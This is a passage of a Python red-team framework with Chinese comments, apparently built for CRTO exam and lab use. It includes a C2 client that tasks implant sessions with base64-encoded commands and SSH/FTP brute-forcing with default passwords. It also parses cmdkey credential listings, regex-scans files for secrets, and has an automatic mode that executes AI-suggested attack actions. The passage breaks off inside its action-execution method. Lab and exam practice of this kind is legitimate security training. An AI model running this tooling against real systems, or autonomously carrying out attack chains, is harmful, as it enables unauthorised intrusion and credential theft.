#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🎯 CRTO紅隊助手框架 v2.0
作者: 滲透測試專家
用途: 合法的紅隊演練和認證考試輔助工具

重要聲明:
- 本工具僅用於合法的安全測試和教育目的
- 使用者必須遵守相關法律法規
- 禁止用於未經授權的系統攻擊
"""

import os
import sys
import time
import json
import socket
import threading
import subprocess
import platform
import hashlib
from datetime import datetime
from typing import Dict, List, Optional, Any
import logging
from pathlib import Path
import xml.etree.ElementTree as ET
import concurrent.futures
import re # Added for regex
from urllib.parse import urljoin # Added for urljoin
import base64
import random
import requests
from rich.console import Console
from rich.table import Table
from rich.layout import Layout
from rich import box
import uuid
import argparse
import ollama
console = Console()
try:
    from bs4 import BeautifulSoup
except ImportError:
    BeautifulSoup = None # 優雅地處理缺失
try:
    from rich.progress import track, Progress
    from rich.panel import Panel
except ImportError:
    console.print("請安裝依賴: pip install rich")
    sys.exit(1)
try:
    import colorama
    from colorama import Fore, Back, Style
    colorama.init()
except ImportError:
    console.print("請安裝依賴: pip install colorama")
    sys.exit(1)





# Removed: from crto_red_team_assistant import (...) to avoid circular import

class OutputAnalyzer:
    """
    v1.0: 用於解析各種命令的原始字串輸出，並將其轉換為結構化數據。
    """
    def __init__(self):
       self.console = console
    def parse_whoami_output(self, output: str) -> Dict[str, Any]:
        """
        解析 `whoami` 命令的輸出。
        """
        user_info = {}
        lines = output.strip().split('\n')
        for line in lines:
            if "User Name" in line:
                user_info["user_name"] = line.split(":", 1)[1].strip()
            elif "SID" in line:
                user_info["sid"] = line.split(":", 1)[1].strip()
            elif "Group Name" in line:
                if "groups" not in user_info:
                    user_info["groups"] = []
                user_info["groups"].append(line.split(":", 1)[1].strip())
        return user_info

    def parse_ipconfig_output(self, output: str) -> List[Dict[str, Any]]:
        """
        解析 `ipconfig /all` 命令的輸出。
        """
        interfaces = []
        current_interface = {}
        lines = output.strip().split('\n')

        for line in lines:
            line = line.strip()
            if not line:
                continue

            # 檢測新的適配器
            if "adapter" in line.lower() and ":" in line:
                if current_interface:
                    interfaces.append(current_interface)
                current_interface = {"name": line.split(":")[0].strip()}
            elif current_interface:
                if "IPv4 Address" in line and ":" in line:
                    current_interface["ipv4_address"] = line.split(":", 1)[1].split("(Preferred)")[0].strip()
                elif "Subnet Mask" in line and ":" in line:
                    current_interface["subnet_mask"] = line.split(":", 1)[1].strip()
                elif "Default Gateway" in line and ":" in line:
                    current_interface["default_gateway"] = line.split(":", 1)[1].strip()
                elif "DNS Servers" in line and ":" in line:
                    dns_servers = line.split(":", 1)[1].strip()
                    current_interface["dns_servers"] = [s.strip() for s in dns_servers.split(',')]
                elif "Physical Address" in line and ":" in line:
                    current_interface["mac_address"] = line.split(":", 1)[1].strip()
        
        if current_interface:
            interfaces.append(current_interface)
        
        return interfaces

    def parse_net_domain_output(self, output: str, command_executed: str) -> List[str]:
        """
        解析 `net user /domain`, `net group "Domain Admins" /domain` 等命令的輸出。
        """
        parsed_items = []
        lines = output.strip().split('\n')

        # 簡單地從輸出中提取用戶名或組名
        # 這些命令的輸出格式通常是列表，然後是分隔符
        if "net user /domain" in command_executed:
            # 跳過標題和分隔符
            in_users_list = False
            for line in lines:
                if "----" in line: # 通常是分隔線
                    in_users_list = True
                    continue
                if in_users_list and line.strip() and not line.startswith("The command completed successfully."):
                    # 分割行，提取可能的用戶名
                    users_on_line = line.split()
                    for user in users_on_line:
                        if user.strip() and not user.startswith("The"): # 再次檢查，確保不是成功消息
                            parsed_items.append(user.strip())
            # 移除重複項
            parsed_items = list(set(parsed_items))

        elif "net group" in command_executed:
            # 類似地，處理 net group 的輸出
            in_members_list = False
            for line in lines:
                if "----" in line:
                    in_members_list = True
                    continue
                if in_members_list and line.strip() and not line.startswith("The command completed successfully."):
                    members_on_line = line.split()
                    for member in members_on_line:
                        if member.strip() and not member.startswith("The"):
                            parsed_items.append(member.strip())
            # 移除重複項
            parsed_items = list(set(parsed_items))

        return parsed_items

    def parse_dir_output(self, output: str) -> List[Dict[str, str]]:
        """
        解析 `dir` 命令的輸出。
        """
        files_and_dirs = []
        lines = output.strip().split('\n')

        for line in lines:
            line = line.strip()
            if not line:
                continue
            
            # 過濾掉開頭和結尾的摘要信息
            if line.startswith("Volume in drive") or \
               line.startswith("Volume Serial Number") or \
               line.startswith("Directory of") or \
               line.endswith("File(s)") or \
               line.endswith("Dir(s)"):
                continue

            match = re.match(r'(\d{2}/\d{2}/\d{4})\s+(\d{2}:\d{2}\s+[AP]M)\s+(<DIR>|\d+)\s+(.*)', line)
            if match:
                date, time_str, type_or_size, name = match.groups()
                files_and_dirs.append({
                    "name": name.strip(),
                    "type": "directory" if type_or_size == "<DIR>" else "file",
                    "date": date,
                    "time": time_str,
                    "size": int(type_or_size) if type_or_size != "<DIR>" else None
                })
        return files_and_dirs

    def parse_cmdkey_list_output(self, output: str) -> List[Dict[str, str]]:
        """
        解析 `cmdkey /list` 命令的輸出。
        """
        credentials = []
        current_cred = {}
        lines = output.strip().split('\n')

        for line in lines:
            line = line.strip()
            if not line:
                if current_cred: # 新的憑證開始，保存上一個
                    credentials.append(current_cred)
                    current_cred = {}
                continue

            if "Target:" in line:
                if current_cred: # 確保前一個憑證被保存
                    credentials.append(current_cred)
                current_cred = {"Target": line.split(":", 1)[1].strip()}
            elif "Type:" in line and current_cred:
                current_cred["Type"] = line.split(":", 1)[1].strip()
            elif "User:" in line and current_cred:
                current_cred["User"] = line.split(":", 1)[1].strip()
            elif "LocalName:" in line and current_cred:
                current_cred["LocalName"] = line.split(":", 1)[1].strip()
            elif "Comment:" in line and current_cred:
                current_cred["Comment"] = line.split(":", 1)[1].strip()
        
        if current_cred: # 添加最後一個憑證
            credentials.append(current_cred)
        
        return credentials
    def parse_systeminfo_output(self, output: str) -> Dict[str, Any]:
        """
        解析 `systeminfo` 命令的輸出。
        """
        info = {}
        lines = output.strip().split('\n')
        for line in lines:
            if ':' in line:
                key, value = line.split(':', 1)
                info[key.strip()] = value.strip()
        return info

    def parse_whoami_priv_output(self, output: str) -> List[str]:
        """
        解析 `whoami /priv` 命令的輸出，列出所有特權。
        """
        privileges = []
        lines = output.strip().split('\n')
        # 查找包含特權列表的部分
        start_parsing = False
        for line in lines:
            if "Privilege Name" in line and "State" in line: # 表格標頭
                start_parsing = True
                continue
            if start_parsing and line.strip() and not line.startswith("="):
                parts = line.split(maxsplit=2)
                if len(parts) >= 1:
                    privileges.append(parts[0].strip())
        return privileges
    def parse_netstat_output(self, output: str) -> List[Dict[str, Any]]:
        """
        解析 `netstat -ano` 命令的輸出。
        """
        connections = []
        lines = output.strip().split('\n')
        # 尋找包含連接信息的行 (通常在第二個 ------ 分隔符之後)
        start_parsing = False
        for line in lines:
            if start_parsing and line.strip() and not line.startswith("Proto"): # 跳過標頭
                parts = line.split(maxsplit=5) # Proto LocalAddress ForeignAddress State PID
                if len(parts) >= 5:
                    try:
                        connections.append({
                            "protocol": parts[0],
                            "local_address": parts[1],
                            "foreign_address": parts[2],
                            "state": parts[3],
                            "pid": int(parts[4])
                        })
                    except ValueError:
                        continue # 可能有不完整的行
            elif "Proto" in line and "Local Address" in line and "Foreign Address" in line and "State" in line:
                start_parsing = True
        return connections
    def parse_tasklist_output(self, output: str) -> List[Dict[str, Any]]:
        """
        解析 `tasklist` 命令的輸出。
        """
        processes = []
        lines = output.strip().split('\n')
        # 查找包含進程信息的行
        start_parsing = False
        for line in lines:
            if "=========" in line and not start_parsing: # 找到分隔線開始解析
                start_parsing = True
                continue
            if start_parsing and line.strip() and not "Image Name" in line: # 跳過標頭
                parts = line.split(maxsplit=5)
                if len(parts) >= 5:
                    try:
                        processes.append({
                            "image_name": parts[0],
                            "pid": int(parts[1]),
                            "session_name": parts[2],
                            "session_num": int(parts[3]),
                            "mem_usage": parts[4] # 例如 "10,240 K"
                        })
                    except ValueError:
                        continue # 可能有不完整的行
        return processes
    def parse_service_config_output(self, output: str) -> Dict[str, Any]:
        """
        解析 `sc qc <service_name>` 命令的輸出。
        """
        service_info = {}
        lines = output.strip().split('\n')
        for line in lines:
            line = line.strip()
            if ':' in line and not line.startswith("[") and not line.startswith("DESCRIPTION"):
                key, value = line.split(':', 1)
                service_info[key.strip()] = value.strip()
        return service_info
    def parse_file_content_for_creds(self, file_content: str) -> List[Dict[str, str]]:
        """
        從文件內容中解析常見的憑證模式（例如，密碼、API Key）。
        """
        found_creds = []
        # 簡單的密碼和 API Key 正則表達式示例
        # 實際應用中會更複雜和精確
        password_patterns = [
            r"password\s*=\s*['\"]?([^'\"\s,]+)['\"]?",
            r"pwd\s*=\s*['\"]?([^'\"\s,]+)['\"]?",
            r"api_key\s*=\s*['\"]?([^'\"\s,]+)['\"]?",
            r"secret\s*=\s*['\"]?([^'\"\s,]+)['']?"
        ]

        for pattern in password_patterns:
            matches = re.findall(pattern, file_content, re.IGNORECASE)
            for match in matches:
                found_creds.append({"type": "generic_credential", "value": match.strip()})
        
        return found_creds
class C2Client:
    """
    v1.0: 負責處理與 C2 監聽器的 HTTP/S 通信，包括發送命令和接收輸出。
    """
    def __init__(self, c2_url: str, session_timeout: int = 30):
        """
        初始化 C2 客戶端。

        Args:
            c2_url: C2 監聽器的基本 URL (例如 https://127.0.0.1:8443)。
            session_timeout: 從 C2 獲取結果的超時時間 (秒)。
        """
        self.c2_url = c2_url.rstrip('/')
        self.session_timeout = session_timeout
        self.console = Console()
        self.session_id = None # 當前會話ID
        self.task_id_counter = 0 # 任務ID計數器

        # 由於是 HTTPS，需要處理證書問題。在實驗環境中，通常會禁用驗證。
        self.verify_ssl = False # 在生產環境中應為 True，並配置正確證書

    def get_sessions(self) -> List[Dict[str, Any]]:
        """
        從 C2 監聽器獲取所有活躍的植入物會話。
        """
        try:
            response = requests.get(f"{self.c2_url}/api/v1/sessions", verify=self.verify_ssl, timeout=5)
            response.raise_for_status() # 對於 4xx/5xx 錯誤拋出異常
            sessions = response.json().get('sessions', [])
            self.console.print(f"[green]✅ 成功獲取 {len(sessions)} 個 C2 會話。[/green]")
            return sessions
        except requests.exceptions.ConnectionError as e:
            self.console.print(f"[bold red]❌ 無法連接到 C2 監聽器 ({self.c2_url}): {e}[/bold red]")
            return []
        except requests.exceptions.RequestException as e:
            self.console.print(f"[bold red]❌ 獲取 C2 會話時發生錯誤: {e}[/bold red]")
            return []

    def set_active_session(self, session_id: str) -> bool:
        """
        設置當前活躍的會話 ID。
        """
        sessions = self.get_sessions()
        if any(s['id'] == session_id for s in sessions):
            self.session_id = session_id
            self.console.print(f"[green]✅ 已設定活躍會話 ID: {session_id}.[/green]")
            return True
        self.console.print(f"[bold red]❌ 無效的會話 ID: {session_id}.[/bold red]")
        return False

    def send_command(self, command: str, session_id: Optional[str] = None) -> Optional[str]:
        """
        向指定的植入物會話發送命令並獲取輸出。
        """
        target_session_id = session_id if session_id else self.session_id
        if not target_session_id:
            self.console.print("[bold red]❌ 錯誤: 未指定會話 ID 且沒有活躍會話。[/bold red]")
            return None

        self.task_id_counter += 1
        task_id = f"task_{self.task_id_counter}"

        try:
            # 1. 將命令提交為任務
            task_data = {"session_id": target_session_id, "task_id": task_id, "command": base64.b64encode(command.encode()).decode()}
            response = requests.post(f"{self.c2_url}/api/v1/tasks/submit", json=task_data, verify=self.verify_ssl, timeout=10)
            response.raise_for_status()
            self.console.print(f"[green]✅ 命令 '{command}' 已提交給會話 {target_session_id} (任務ID: {task_id})。[/green]")

            # 2. 輪詢結果
            start_time = time.time()
            while time.time() - start_time < self.session_timeout:
                result_data = {"session_id": target_session_id, "task_id": task_id}
                response = requests.post(f"{self.c2_url}/api/v1/results/get", json=result_data, verify=self.verify_ssl, timeout=10)
                response.raise_for_status()
                
                result_json = response.json()
                if result_json.get('status') == 'completed' and result_json.get('output') is not None:
                    output = base64.b64decode(result_json['output']).decode(errors='ignore')
                    self.console.print(f"[green]✅ 從會話 {target_session_id} 收到命令輸出 (任務ID: {task_id}).[/green]")
                    self.console.print("[dim]---- 命令輸出 ----[/dim]")
                    self.console.print(output)
                    self.console.print("[dim]----------------[/dim]")
                    return output
                elif result_json.get('status') == 'pending':
                    self.console.print("[dim]⏳ 等待命令結果...[/dim]")
                    time.sleep(2) # 等待2秒後再次輪詢
                else:
                    self.console.print(f"[yellow]⚠️ C2 返回未知狀態或錯誤: {result_json}[/yellow]")
                    return None
            
            self.console.print(f"[bold red]❌ 從會話 {target_session_id} 獲取命令結果超時 (任務ID: {task_id}).[/bold red]")
            return None

        except requests.exceptions.ConnectionError as e:
            self.console.print(f"[bold red]❌ 無法連接到 C2 監聽器 ({self.c2_url}): {e}[/bold red]")
            return None
        except requests.exceptions.RequestException as e:
            self.console.print(f"[bold red]❌ 向 C2 發送命令或獲取結果時發生錯誤: {e}[/bold red]")
            return None
        except Exception as e:
            self.console.print(f"[bold red]❌ 處理 C2 通信時發生未知錯誤: {e}[/bold red]")
            return None

class CRTORedTeamAssistant:
    """CRTO紅隊助手框架 - 專業版"""
    
    def __init__(self):
        """初始化框架"""
        self.version = "2.0"
        self.name = "CRTO紅隊助手框架"
        self.start_time = datetime.now()
        
        # 合規性檢查
        self.compliance_mode = "training"  # training, exam, lab
        self.max_threads = 10
        self.request_delay = 0.1
        
        # 核心模組
        try:
            self.network_scanner = NetworkScanner()
        except EnvironmentError as e:
            console.print(f"[bold red]❌ 核心模組初始化失敗: {e}[/bold red]")
            sys.exit(1)
            
        self.web_analyzer = WebAnalyzer()
        self.credential_manager = CredentialManager()
        self.evidence_collector = EvidenceCollector()
        self.report_generator = ReportGenerator()
        self.internal_recon = InternalRecon()
        self.privilege_escalation_checker = PrivilegeEscalationChecker()
        self.credential_dumper = CredentialDumper()
        self.lateral_movement = LateralMovement()
        self.kerberos_attacker = KerberosAttacker()
        self.evasion = Evasion()
        self.loot_manager = LootManager() # 新增: LootManager 初始化
        self.ai_suggestion_engine = AISuggestionEngine() # 初始化AI建議引擎
        self.output_analyzer = OutputAnalyzer() # 初始化輸出分析器
        self.c2_client = None # 稍後在 scan 方法中初始化 C2 客戶端
        
        # 狀態追蹤
        self.findings = []
        self.targets = []
        self.credentials = {}
        self.session_log = []
        
        # 設置日誌
        self.setup_logging()
        
        console.print(f"[green]✅ {self.name} v{self.version} 初始化完成[/green]")
        console.print(f"[yellow]⚠️  合規模式: {self.compliance_mode}[/yellow]")
    
    def setup_logging(self):
        """設置日誌系統"""
        log_dir = "logs"
        if not os.path.exists(log_dir):
            os.makedirs(log_dir)
        
        log_file = os.path.join(log_dir, f"crto_session_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log")
        
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(log_file, encoding='utf-8'),
                logging.StreamHandler()
            ]
        )
        
        self.logger = logging.getLogger(__name__)
        self.logger.info(f"CRTO框架啟動 - 版本 {self.version}")
    
    def display_banner(self):
        """顯示橫幅"""
        banner = f"""
╔══════════════════════════════════════════════════════════════╗
║                   🎯 CRTO紅隊助手框架 v{self.version}                   ║
║                                                              ║
║  專為CRTO認證考試和合法紅隊演練設計的專業工具                      ║
║                                                              ║
║  核心功能:                                                    ║
║  • 網路偵察與掃描                                              ║
║  • Web應用程式安全測試                                          ║
║  • 憑證管理與分析                                              ║
║  • 證據收集與報告生成                                          ║
║  • MITRE ATT&CK技術對應                                      ║
║                                                              ║
║  ⚠️  僅用於合法授權的安全測試                                   ║
╚══════════════════════════════════════════════════════════════╝
        """
        console.print(banner, style="cyan")
    
    def display_main_menu(self):
        """顯示主菜單"""
        table = Table(title="🎯 CRTO紅隊助手框架 - 主功能選單")
        table.add_column("編號", justify="center", style="cyan")
        table.add_column("功能", style="magenta")
        table.add_column("描述", style="green")
        table.add_column("MITRE ATT&CK", style="yellow")
        
        # 偵察功能
        table.add_row("1", "🔍 網路偵察", "端口掃描、服務枚舉", "T1046")
        table.add_row("2", "🌐 Web應用掃描", "Web漏洞檢測", "T1190")
        table.add_row("3", "📋 域枚舉", "AD環境信息收集", "T1087")
        
        # 初始訪問
        table.add_row("4", "🎯 漏洞利用", "已知漏洞利用", "T1190")
        table.add_row("5", "🔑 憑證測試", "弱憑證檢測", "T1110")
        table.add_row("6", "📧 釣魚模擬", "社交工程測試", "T1566")
        
        # 後利用
        table.add_row("7", "🏃 橫向移動", "內網滲透", "T1021")
        table.add_row("8", "⬆️ 權限提升", "提權技術", "T1548")
        table.add_row("9", "💾 持久化", "持久化技術", "T1053")
        table.add_row("10", "🤖 AI輔助掃描", "自動化攻擊鏈", "N/A")
        
        # HTB 攻擊
        table.add_row("14", "🎯 HTB自動攻擊", "HackTheBox完整攻擊鏈", "全鏈攻擊")
        table.add_row("15", "🏠 本地測試", "快速測試本地環境", "本地掃描")
        
        # 工具與報告
        table.add_row("11", "📊 生成報告", "專業測試報告", "N/A")
        table.add_row("12", "🔧 工具管理", "外部工具整合", "N/A")
        table.add_row("13", "⚙️ 設置選項", "框架配置", "N/A")
        
        table.add_row("0", "❌ 退出", "結束程式", "N/A")
        
        console.print(table)
    
    def network_reconnaissance(self):
        """網路偵察功能"""
        console.print("\n[bold cyan]🔍 網路偵察模組[/bold cyan]")
        
        target = console.input("[yellow]請輸入目標IP或域名: [/yellow]")
        if not target:
            console.print("[red]❌ 目標不能為空[/red]")
            return
        
        profile = console.input("[yellow]請選擇掃描策略 (quick, default, full) [default]: [/yellow]").strip() or "default"
        
        # 記錄到session
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'network_reconnaissance',
            'target': target,
            'technique': 'T1046'
        })
        
        # 執行掃描
        results = self.network_scanner.run_scan(target, profile=profile)
        
        if results and results.get('hosts'):
            host_results = results['hosts'][0] # 假設只掃描一個目標
            self.findings.extend(host_results.get('ports', []))
            console.print(f"[green]✅ 發現 {len(host_results.get('ports', []))} 個開放端口[/green]")
            
            # 顯示結果
            table = Table(title=f"掃描結果 - {host_results.get('address', target)}")
            table.add_column("端口", justify="center", style="cyan")
            table.add_column("狀態", justify="center", style="green")
            table.add_column("服務", style="magenta")
            table.add_column("版本", style="yellow")
            
            for port_info in host_results.get('ports', []):
                table.add_row(
                    str(port_info.get('port_id')),
                    port_info.get('state'),
                    port_info.get('service'),
                    port_info.get('version', 'N/A')
                )
            
            console.print(table)
        else:
            console.print("[yellow]⚠️ 未發現開放端口或掃描失敗[/yellow]")
    
    def web_application_scan(self):
        """Web應用程式掃描"""
        console.print("\n[bold cyan]🌐 Web應用程式掃描模組[/bold cyan]")
        
        target_url = console.input("[yellow]請輸入目標URL: [/yellow]")
        if not target_url.startswith(('http://', 'https://')):
            target_url = 'http://' + target_url
        
        # 記錄到session
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'web_application_scan',
            'target': target_url,
            'technique': 'T1190'
        })
        
        # 執行Web掃描
        results = self.web_analyzer.analyze_target(target_url)
        
        if results:
            self.findings.extend(results)
            console.print(f"[green]✅ 完成Web應用掃描[/green]")
            
            # 顯示結果
            for result in results:
                if result['risk_level'] == 'High':
                    console.print(f"[red]🚨 高風險: {result['finding']}[/red]")
                elif result['risk_level'] == 'Medium':
                    console.print(f"[yellow]⚠️ 中風險: {result['finding']}[/yellow]")
                else:
                    console.print(f"[blue]ℹ️ 低風險: {result['finding']}[/blue]")
    
    def domain_enumeration(self):
        """域枚舉功能"""
        console.print("\n[bold cyan]📋 域枚舉模組[/bold cyan]")
        
        domain = console.input("[yellow]請輸入域名: [/yellow]")
        if not domain:
            console.print("[red]❌ 域名不能為空[/red]")
            return
        
        # 記錄到session
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'domain_enumeration',
            'target': domain,
            'technique': 'T1087'
        })
        
        console.print(f"[blue]🔍 正在枚舉域: {domain}[/blue]")
        
        # DNS枚舉
        dns_results = self._dns_enumeration(domain)
        
        # 子域枚舉
        subdomain_results = self._subdomain_enumeration(domain)
        
        # 顯示結果
        if dns_results or subdomain_results:
            table = Table(title=f"域枚舉結果 - {domain}")
            table.add_column("類型")
            table.add_column("記錄")
            table.add_column("值")
            
            for result in dns_results:
                table.add_row("DNS", result['type'], result['value'])
            
            for subdomain in subdomain_results:
                table.add_row("子域", subdomain, "發現")
            
            console.print(table)
    
    def _dns_enumeration(self, domain):
        """DNS枚舉"""
        results = []
        try:
            import dns.resolver
            
            record_types = ['A', 'AAAA', 'MX', 'NS', 'TXT', 'CNAME']
            
            for record_type in record_types:
                try:
                    answers = dns.resolver.resolve(domain, record_type)
                    for rdata in answers:
                        results.append({
                            'type': record_type,
                            'value': str(rdata)
                        })
                except:
                    continue
                    
        except ImportError:
            console.print("[yellow]⚠️ 需要安裝dnspython: pip install dnspython[/yellow]")
        
        return results
    
    def _subdomain_enumeration(self, domain):
        """子域枚舉"""
        subdomains = []
        common_subdomains = [
            'www', 'mail', 'ftp', 'admin', 'test', 'dev', 'api', 
            'staging', 'beta', 'demo', 'secure', 'vpn', 'portal'
        ]
        
        for subdomain in common_subdomains:
            full_domain = f"{subdomain}.{domain}"
            try:
                socket.gethostbyname(full_domain)
                subdomains.append(full_domain)
            except socket.gaierror:
                continue
        
        return subdomains
    
    def credential_testing(self):
        """憑證測試功能"""
        console.print("\n[bold cyan]🔑 憑證測試模組[/bold cyan]")
        
        target = console.input("[yellow]請輸入目標服務 (IP:PORT): [/yellow]")
        service = console.input("[yellow]請輸入服務類型 (ssh/rdp/smb/ftp): [/yellow]")
        
        if not target or not service:
            console.print("[red]❌ 目標和服務類型不能為空[/red]")
            return
        
        # 記錄到session
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'credential_testing',
            'target': target,
            'service': service,
            'technique': 'T1110'
        })
        
        # 使用常見憑證列表
        common_creds = [
            ('admin', 'admin'),
            ('administrator', 'administrator'),
            ('root', 'root'),
            ('admin', 'password'),
            ('admin', '123456'),
            ('guest', 'guest'),
            ('test', 'test')
        ]
        
        console.print(f"[blue]🔍 測試 {len(common_creds)} 組常見憑證...[/blue]")
        
        successful_creds = []
        for username, password in track(common_creds, description="測試憑證..."):
            if self._test_credential(target, service, username, password):
                successful_creds.append((username, password))
                console.print(f"[green]✅ 成功: {username}:{password}[/green]")
            
            time.sleep(self.request_delay)  # 避免被封鎖
        
        if successful_creds:
            self.credentials[target] = successful_creds
            console.print(f"[green]🎉 發現 {len(successful_creds)} 組有效憑證[/green]")
        else:
            console.print("[yellow]⚠️ 未發現有效憑證[/yellow]")
    
    def _test_credential(self, target, service, username, password):
        """測試單組憑證"""
        try:
            if service.lower() == 'ssh':
                return self._test_ssh_credential(target, username, password)
            elif service.lower() == 'ftp':
                return self._test_ftp_credential(target, username, password)
            else:
                return False
        except:
            return False
    
    def _test_ssh_credential(self, target, username, password):
        """測試SSH憑證"""
        try:
            import paramiko
            
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            host, port = target.split(':') if ':' in target else (target, 22)
            port = int(port)
            
            ssh.connect(host, port=port, username=username, password=password, timeout=5)
            ssh.close()
            return True
        except:
            return False
    
    def _test_ftp_credential(self, target, username, password):
        """測試FTP憑證"""
        try:
            import ftplib
            
            host, port = target.split(':') if ':' in target else (target, 21)
            port = int(port)
            
            ftp = ftplib.FTP()
            ftp.connect(host, port, timeout=5)
            ftp.login(username, password)
            ftp.quit()
            return True
        except:
            return False
    
    def generate_report(self):
        """生成測試報告"""
        console.print("\n[bold cyan]📊 生成測試報告[/bold cyan]")
        
        if not self.findings and not self.session_log:
            console.print("[yellow]⚠️ 沒有發現或活動記錄可生成報告[/yellow]")
            return
        
        report_data = {
            'session_info': {
                'start_time': self.start_time.isoformat(),
                'end_time': datetime.now().isoformat(),
                'duration': str(datetime.now() - self.start_time),
                'compliance_mode': self.compliance_mode
            },
            'summary': {
                'total_findings': len(self.findings),
                'total_activities': len(self.session_log),
                'targets_tested': len(set(log['target'] for log in self.session_log)),
                'credentials_found': sum(len(creds) for creds in self.credentials.values())
            },
            'findings': self.findings,
            'activities': self.session_log,
            'credentials': self.credentials
        }
        
        # 生成報告文件
        report_filename = f"crto_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        
        with open(report_filename, 'w', encoding='utf-8') as f:
            json.dump(report_data, f, ensure_ascii=False, indent=2)
        
        console.print(f"[green]✅ 報告已生成: {report_filename}[/green]")
        
        # 顯示摘要
        table = Table(title="測試摘要")
        table.add_column("項目")
        table.add_column("數量", justify="right")
        
        table.add_row("測試目標", str(report_data['summary']['targets_tested']))
        table.add_row("發現項目", str(report_data['summary']['total_findings']))
        table.add_row("執行活動", str(report_data['summary']['total_activities']))
        table.add_row("有效憑證", str(report_data['summary']['credentials_found']))
        
        console.print(table)
    
    def settings_menu(self):
        """設置選單"""
        console.print("\n[bold cyan]⚙️ 框架設置[/bold cyan]")
        
        table = Table(title="當前設置")
        table.add_column("設置項目")
        table.add_column("當前值")
        
        table.add_row("合規模式", self.compliance_mode)
        table.add_row("最大線程", str(self.max_threads))
        table.add_row("請求延遲", f"{self.request_delay}秒")
        
        console.print(table)
        
        # 設置選項
        choice = console.input("\n[yellow]修改設置 (1.合規模式 2.線程數 3.延遲 0.返回): [/yellow]")
        
        if choice == '1':
            mode = console.input("[yellow]輸入合規模式 (training/exam/lab): [/yellow]")
            if mode in ['training', 'exam', 'lab']:
                self.compliance_mode = mode
                console.print(f"[green]✅ 合規模式已設為: {mode}[/green]")
        elif choice == '2':
            try:
                threads = int(console.input("[yellow]輸入最大線程數 (1-50): [/yellow]"))
                if 1 <= threads <= 50:
                    self.max_threads = threads
                    console.print(f"[green]✅ 最大線程已設為: {threads}[/green]")
            except ValueError:
                console.print("[red]❌ 請輸入有效數字[/red]")
        elif choice == '3':
            try:
                delay = float(console.input("[yellow]輸入請求延遲秒數 (0.1-5.0): [/yellow]"))
                if 0.1 <= delay <= 5.0:
                    self.request_delay = delay
                    console.print(f"[green]✅ 請求延遲已設為: {delay}秒[/green]")
            except ValueError:
                console.print("[red]❌ 請輸入有效數字[/red]")
    
    def run(self):
        """運行主程式"""
        self.logger.info("CRTO紅隊助手框架啟動")
        self.display_banner() # 添加這行，如果它之前被意外移除
        try:
            while True:
                self.display_main_menu()
                choice = console.input("\n[yellow]請選擇功能 (0-15): [/yellow]")
                
                if choice == '0':
                    console.print("[green]👋 感謝使用CRTO紅隊助手框架![/green]")
                    break
                elif choice == '1':
                    self.network_reconnaissance()
                elif choice == '2':
                    self.web_application_scan()
                elif choice == '3':
                    self.domain_enumeration()
                elif choice == '5': # 憑證測試
                    self.credential_testing()
                elif choice == '10': # AI輔助掃描
                    target_ip = console.input("[yellow]請輸入目標IP進行AI輔助掃描: [/yellow]")
                    if target_ip:
                        mode_choice = console.input("[yellow]選擇模式 (1.互動式 2.全自動) [1]: [/yellow]").strip() or "1"
                        if mode_choice == '1':
                            self.scan(target_ip, interactive=True)
                        elif mode_choice == '2':
                            self.scan(target_ip, auto_mode=True)
                        else:
                            self.console.print("[red]❌ 無效的模式選擇。[/red]")
                    else:
                        self.console.print("[red]❌ 目標IP不能為空。[/red]")
                elif choice == '11': # 生成報告
                    self.generate_report()
                elif choice == '13': # 設置選項
                    self.settings_menu() # 這裡應該是 settings_menu 而不是 configure_settings
                elif choice == '4': # 權限提升
                    self.privilege_escalation_menu()
                elif choice == '6': # 憑證存取
                    self.credential_access_menu()
                elif choice == '7': # 橫向移動
                    self.lateral_movement_menu()
                elif choice == '8': # 持久化
                    self.persistence_menu()
                elif choice == '9': # 防禦規避
                    self.defense_evasion_menu()
                elif choice == '12': # 戰利品管理
                    self.loot_manager.display_loot_summary()
                elif choice == '14': # HTB自動攻擊
                    self.htb_auto_attack()
                else:
                    console.print("[yellow]⚠️ 功能開發中或無效選擇[/yellow]")
                
                console.input("\n[dim]按Enter繼續...[/dim]")
                
        except KeyboardInterrupt:
            console.print("\n[yellow]⚠️ 程式被用戶中斷[/yellow]")
        except Exception as e:
            console.print(f"[red]❌ 程式錯誤: {str(e)}[/red]")
            self.logger.error(f"程式錯誤: {str(e)}")

    def _parse_suggestions_to_actions(self, suggestions: List[str]) -> List[Dict[str, Any]]:
        """
        解析 AI 生成的建議字串，將其轉換為可執行的命令和參數字典。
        預期格式: "action param1='value1', param2='value2'"

        Args:
            suggestions: 包含 AI 建議字串的列表。

        Returns:
            一個包含字典的列表，每個字典代表一個可執行的動作，包含 'action' 和 'params' 鍵。
        """
        parsed_actions = []
        for suggestion_str in suggestions:
            try:
                parts = suggestion_str.split(' ', 1)
                action = parts[0].strip()
                params_str = parts[1].strip() if len(parts) > 1 else ""
                
                params = {}
                if params_str:
                    # 修正正則表達式，使其能處理單引號、雙引號或無引號的值
                    # 匹配 'key=value'、'key="value with spaces"' 或 'key=value_no_spaces'
                    param_matches = re.findall(r"([a-zA-Z0-9_]+)=(?:'([^']*)'|\"([^\"]*)\"|([^, ]+))(?:,|$|\s*$)", params_str)
                    
                    for match in param_matches:
                        key = match[0].strip()
                        # 值可能在 group 1 (單引號), group 2 (雙引號), 或 group 3 (無引號)
                        value = match[1] or match[2] or match[3]
                        params[key] = value.strip() # 再次清理

                parsed_actions.append({"action": action, "params": params})
            except Exception as e:
                self.console.print(f"[bold red]❌ 解析 AI 建議失敗: {suggestion_str} - {e}[/bold red]")
                continue
        return parsed_actions

    def _execute_action(self, action_data: Dict[str, Any]):
        """
        根據解析後的動作數據，執行相應的攻擊模組方法。

        Args:
            action_data: 包含 'action' 和 'params' 的字典。
        """
        action = action_data.get('action')
        params = action_data.get('params', {})
        
        self.console.print(f"\n[bold green]執行 AI 建議動作: [/bold green][cyan]{action}[/cyan] [dim]{params}[/dim]")

        command_executed = None
        command_success = False
        command_output = ""
        error_message = ""

        try:
